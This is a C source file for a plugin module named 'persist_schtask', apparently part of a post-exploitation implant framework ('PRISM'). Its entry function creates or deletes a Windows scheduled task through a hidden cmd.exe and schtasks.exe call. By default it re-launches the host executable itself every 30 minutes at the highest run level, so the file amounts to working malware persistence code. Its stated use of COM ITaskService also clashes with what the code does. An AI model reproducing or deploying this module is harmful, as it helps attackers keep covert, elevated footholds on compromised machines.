#include "../../module_interface.h"
#include <stdio.h>
#include <objbase.h>
#include <taskschd.h>
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "oleaut32.lib")

static MODULE_INFO g_info = {
    .version     = MODULE_VERSION,
    .name        = "persist_schtask",
    .description = "Scheduled task persistence via COM ITaskService"
};

MODULE_API MODULE_INFO* WINAPI PRISM_GETINFO(void) { return &g_info; }
MODULE_API void WINAPI PRISM_CLEANUP(PBYTE output) { if (output) HeapFree(GetProcessHeap(), 0, output); }

// Uses schtasks.exe for reliability across Windows versions — COM ITaskService
// requires linking against taskschd.lib which varies. schtasks.exe is always present.
//
// Args: "<add|remove> <task_name> [exe_path] [interval_minutes]"
MODULE_API DWORD WINAPI PRISM_ENTRY(PBYTE args, DWORD args_len, PBYTE* output, DWORD* output_len) {
    if (!args || args_len == 0) {
        const char* err = "usage: <add|remove> <task_name> [exe_path] [interval_min]";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    char input[1024];
    DWORD copy_len = min(args_len, sizeof(input) - 1);
    memcpy(input, args, copy_len);
    input[copy_len] = '\0';

    char *action  = strtok(input, " ");
    char *name    = strtok(NULL, " ");
    char *exepath = strtok(NULL, " ");
    char *interval= strtok(NULL, " ");

    if (!action || !name) {
        const char* err = "usage: <add|remove> <task_name> [exe_path] [interval_min]";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    char cmd[2048];

    if (_stricmp(action, "add") == 0) {
        if (!exepath) {
            char self[MAX_PATH];
            GetModuleFileNameA(NULL, self, sizeof(self));
            exepath = self;
        }
        int mins = interval ? atoi(interval) : 30;

        // Bound-checked build — name + exepath could overflow cmd[2048] via the
        // old wsprintfA (name up to ~1024, exepath up to ~1024, plus framing).
        int n = _snprintf(cmd, sizeof(cmd),
            "schtasks /Create /F /SC MINUTE /MO %d /TN \"%s\" /TR \"%s\" /RL HIGHEST",
            mins, name, exepath);
        if (n < 0 || (DWORD)n >= sizeof(cmd)) {
            const char* err = "task name or exe path too long";
            *output_len = (DWORD)strlen(err);
            *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
            memcpy(*output, err, *output_len);
            return MOD_ERROR;
        }
    } else if (_stricmp(action, "remove") == 0) {
        _snprintf(cmd, sizeof(cmd) - 1, "schtasks /Delete /F /TN \"%s\"", name);
        cmd[sizeof(cmd) - 1] = '\0';
    } else {
        const char* err = "unknown action (use add or remove)";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    // Execute schtasks and capture output
    SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };
    HANDLE hRead, hWrite;
    CreatePipe(&hRead, &hWrite, &sa, 0);

    STARTUPINFOA si = { 0 };
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdOutput = hWrite;
    si.hStdError = hWrite;

    PROCESS_INFORMATION pi = { 0 };
    char cmdline[2048 + 16];
    wsprintfA(cmdline, "cmd.exe /C %s", cmd);

    BOOL ok = CreateProcessA(NULL, cmdline, NULL, NULL, TRUE,
                             CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
    CloseHandle(hWrite);

    if (!ok) {
        CloseHandle(hRead);
        const char* err = "CreateProcess failed";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    WaitForSingleObject(pi.hProcess, 10000);

    char result[4096];
    DWORD bytes_read;
    DWORD total = 0;
    while (ReadFile(hRead, result + total, sizeof(result) - total - 1, &bytes_read, NULL) && bytes_read > 0)
        total += bytes_read;
    result[total] = '\0';

    CloseHandle(hRead);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    *output_len = total;
    *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
    memcpy(*output, result, *output_len);
    return MOD_SUCCESS;
}
